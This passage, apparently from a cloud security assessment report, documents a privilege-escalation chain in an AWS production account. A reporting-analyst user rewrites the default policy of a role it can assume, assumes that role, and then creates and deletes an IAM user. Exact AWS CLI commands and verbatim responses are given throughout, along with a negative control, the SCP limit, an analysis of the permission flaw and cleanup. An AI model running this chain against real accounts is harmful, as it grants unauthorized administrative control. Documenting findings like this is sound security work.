# 2. The Unremarkable Administrator

Starting principal `arn:aws:iam::418274630117:user/reporting-analyst` (an ordinary Finance Ops
reporting analyst in prod `418274630117`). The chain runs entirely in that one account. Each edge
below is self-contained: it quotes its own governing statement, names the limits for that exact
action, and is exercised with the call, the verbatim response, and a live check under the stated
principal. Run suffix `...-20261130093653`, signed into `evidence/audit-export.json`
(`173 events`, `exported: 2026-11-30T09:37:12Z`).

**Negative control (bounds the start):** issued as `reporting-analyst`, `iam:CreateUser` is refused —

```text
aws iam create-user --user-name ncp-20261130093653
-> AccessDenied: User arn:aws:iam::418274630117:user/reporting-analyst
   is not authorized to perform: iam:CreateUser
```

so the starting user is not an administrator, and any admin power below must come from an edge.

---

## Edge 1 — `reporting-analyst` → amend the reader role's policy

- **Current principal:** `arn:aws:iam::418274630117:user/reporting-analyst`.
- **Permission and exact resource:** `iam:CreatePolicyVersion` + `iam:SetDefaultPolicyVersion`
  (`--set-as-default`) on `arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess`.
  **Condition:** none.
- **Governing statement** (from `ReportingAnalystAccess`, retrieved live this run):

  ```json
  { "Sid": "ChainB_AmendReaderPolicy", "Effect": "Allow",
    "Action": ["iam:CreatePolicyVersion","iam:SetDefaultPolicyVersion","iam:DeletePolicyVersion"],
    "Resource": "arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess" }
  ```
- **Effective after all limits:** the boundary `ReportingAnalystBoundary`/`CapRead` lists `iam:*` on
  `*`, so it does not filter these actions; the SCP `AshfordGuardrails` lists no `Deny` for
  `iam:CreatePolicyVersion` or `iam:SetDefaultPolicyVersion`. Effective = Allow.
- **Resulting capability:** the default version of policy `AshfordCrossAcctReaderAccess` (attached to
  role `ashford-crossacct-reader`) now grants IAM user administration.

**Call → response (the authoritative evidence this edge happened):**

```bash
aws iam create-policy-version --policy-arn arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess \
  --set-as-default \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Sid":"ChainProdUserAdmin","Effect":"Allow","Action":["iam:CreateUser","iam:DeleteUser","iam:ListUsers","iam:GetUser","iam:CreateAccessKey"],"Resource":"*"}]}'
```

```json
{ "PolicyVersion": { "VersionId": "v11", "IsDefaultVersion": true,
    "CreateDate": "2026-11-30T09:37:02.484407+00:00",
    "Document": { "Statement": [ { "Sid": "ChainProdUserAdmin", "Effect": "Allow",
      "Action": ["iam:CreateUser","iam:DeleteUser","iam:ListUsers","iam:GetUser","iam:CreateAccessKey"],
      "Resource": "*" } ] } } }
```

**Live check that the resulting capability is real** — read the live default version back; it is the
`ChainProdUserAdmin` statement, so role `ashford-crossacct-reader` now carries `iam:CreateUser`:

```bash
aws iam get-policy-version \
  --policy-arn arn:aws:iam::418274630117:policy/AshfordCrossAcctReaderAccess \
  --version-id v11 --query 'PolicyVersion.Document'
# -> { "Statement":[{ "Sid":"ChainProdUserAdmin","Effect":"Allow",
#      "Action":["iam:CreateUser","iam:DeleteUser","iam:ListUsers","iam:GetUser","iam:CreateAccessKey"],
#      "Resource":"*" }] }
```

---

## Edge 2 — `reporting-analyst` → assume role `ashford-crossacct-reader`

- **Current principal:** `arn:aws:iam::418274630117:user/reporting-analyst`.
- **Permission and exact resource:** `sts:AssumeRole` on
  `arn:aws:iam::418274630117:role/ashford-crossacct-reader`. **Condition:** none.
- **Governing statement** (from `ReportingAnalystAccess`):

  ```json
  { "Sid": "ChainB_AssumeReader", "Effect": "Allow",
    "Action": ["sts:AssumeRole"],
    "Resource": "arn:aws:iam::418274630117:role/ashford-crossacct-reader" }
  ```

  and the role's trust policy (retrieved live), which also shows the role has no boundary:

  ```json
  { "Trust": { "Statement": [ { "Effect": "Allow",
      "Principal": { "AWS": "arn:aws:iam::418274630117:user/reporting-analyst" },
      "Action": "sts:AssumeRole" } ] }, "Boundary": null }
  ```
- **Effective after all limits:** `CapRead` lists `sts:AssumeRole`; the SCP has no `Deny` for
  `sts:AssumeRole`; the trust names exactly this user. Effective = Allow.
- **Resulting capability:** the caller becomes a session of `ashford-crossacct-reader`, a role whose
  default policy is the `ChainProdUserAdmin` statement and which has no permissions boundary;
  the session therefore holds `iam:CreateUser` and `iam:DeleteUser`.

**Call → response (authoritative evidence of the new principal):**

```bash
aws sts assume-role --role-arn arn:aws:iam::418274630117:role/ashford-crossacct-reader \
  --role-session-name task2-reader-20261130093653   # credentials exported, then:
aws sts get-caller-identity
```

```json
{ "Account": "418274630117",
  "Arn": "arn:aws:sts::418274630117:assumed-role/ashford-crossacct-reader/task2-reader-20261130093653" }
```

---

## Edge 3 — reader session → create and delete an IAM user (the live authorization check)

- **Current principal** (verified immediately before the action):

  ```bash
  aws sts get-caller-identity --query Arn --output text
  # -> arn:aws:sts::418274630117:assumed-role/ashford-crossacct-reader/task2-reader-20261130093653
  ```
- **Permission and exact resource:** `iam:CreateUser`, then `iam:DeleteUser`, on an IAM user in
  account `418274630117`. **Condition:** none.
- **Governing statement** (the policy this session's role carries, `ChainProdUserAdmin`):

  ```json
  { "Sid": "ChainProdUserAdmin", "Effect": "Allow",
    "Action": ["iam:CreateUser","iam:DeleteUser","iam:ListUsers","iam:GetUser","iam:CreateAccessKey"],
    "Resource": "*" }
  ```
- **Effective after all limits:** the role has no permissions boundary; the SCP `AshfordGuardrails`
  lists no `Deny` for `iam:CreateUser` / `iam:DeleteUser` (it does deny `iam:CreateAccessKey`, shown
  below). Effective = Allow for user create/delete.
- **Resulting capability:** IAM user lifecycle administration in prod.

**Live authorization check — `iam:CreateUser` executed under the reader session above returns
success:**

```bash
aws iam create-user --user-name task2proof-20261130093653
```

```json
{ "User": { "UserName": "task2proof-20261130093653", "UserId": "AIDADACF8B0F42735A729",
    "Arn": "arn:aws:iam::418274630117:user/task2proof-20261130093653",
    "CreateDate": "2026-11-30T09:37:07.503005+00:00" } }
```

```bash
aws iam list-users --query "Users[?UserName=='task2proof-20261130093653'].Arn" --output text
# -> arn:aws:iam::418274630117:user/task2proof-20261130093653   (exists)
```

**The limit, also under this session:** `ChainProdUserAdmin` grants `iam:CreateAccessKey` and the
role has no boundary, yet the session is refused it — the deny is above the account, i.e. the SCP:

```text
aws iam create-access-key --user-name task2proof-20261130093653
-> AccessDenied: User arn:aws:sts::418274630117:assumed-role/ashford-crossacct-reader/task2-reader-20261130093653
   is not authorized to perform: iam:CreateAccessKey
```

```bash
aws iam delete-user --user-name task2proof-20261130093653   # -> success (no error)
aws iam list-users --query "Users[?UserName=='task2proof-20261130093653'].Arn" --output text
# -> (empty: deleted)
```

---

## The identified principal and bounded authority

The ordinary principal is `user/reporting-analyst`; the administrative identity reached is
`assumed-role/ashford-crossacct-reader/...`, exercising IAM user lifecycle administration in prod
`418274630117`. That authority is bounded: the SCP `AshfordGuardrails` still denies
`iam:CreateAccessKey`, `iam:CreateLoginProfile`, `organizations:LeaveOrganization` and
`account:CloseAccount` (the `CreateAccessKey` denial is demonstrated in Edge 3), so it is IAM
user-management control, not unrestricted administration.

## The composition — two reasonable permissions, one unapproved result

- **`ChainB_AmendReaderPolicy`** (version-management of the reader policy) is reasonable alone:
  the reporting team owns the reader integration, so versioning that one policy is normal
  maintenance, and it does not change the analyst's own access (the Negative control still refuses
  `iam:CreateUser` to the user after Edge 1).
- **`ChainB_AssumeReader`** (assuming the reader role) is reasonable alone: assuming a role to read
  reporting data is not administrative.

The seam: the **same** identity both authors the reader role's policy (Edge 1) and can become that
role (Edge 2). The output of Edge 1 — a reader policy that now contains `iam:CreateUser` — is the
input that makes Edge 2 administrative: the Edge-3 `CreateUser` succeeds under the reader session
but the identical call is refused to the user alone (Negative control). Policy-authorship over a
role and assumption of that role in one principal is the unapproved grant; the role's missing
boundary lets the authored statement take effect, and only the SCP still constrains it.

## Evidence and cleanup

Every response is verbatim from the run with suffix `20261130093653`, all in account
`418274630117`; the signed bundle `evidence/audit-export.json` (`event_count: 173`,
`exported: 2026-11-30T09:37:12Z`) records these management events, and because the chain stays in
one account they are in this account's CloudTrail (`~/trail/418274630117/...`). Cleanup: credentials
unset, identity confirmed back to `user/reporting-analyst`, the reader policy default restored to
baseline version `v1`, and the test user deleted within the run.
